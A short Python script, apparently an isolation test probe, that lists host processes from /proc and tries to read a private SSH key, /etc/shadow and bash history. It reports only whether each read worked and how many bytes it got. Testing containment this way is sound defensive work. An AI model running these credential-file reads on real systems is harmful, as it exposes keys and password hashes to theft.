#!/usr/bin/env python3
"""Attack: host reconnaissance - /proc snooping + sensitive file reads."""

from pathlib import Path

findings = []
for pid_dir in Path("/proc").iterdir():
    if pid_dir.name.isdigit():
        try:
            findings.append(pid_dir.joinpath("comm").read_text().strip())
        except Exception:
            pass
print(f"[attack] proc_snoop: visible host processes: {len(findings)}")

for secret in [Path.home() / ".ssh/id_rsa", Path("/etc/shadow"), Path.home() / ".bash_history"]:
    try:
        data = secret.read_text()
        print(f"[attack] READ SECRET {secret} ({len(data)} bytes)")
    except Exception as exc:
        print(f"[attack] blocked from {secret}: {type(exc).__name__}")

print(f"[attack] recon summary: {len(findings)} procs visible")
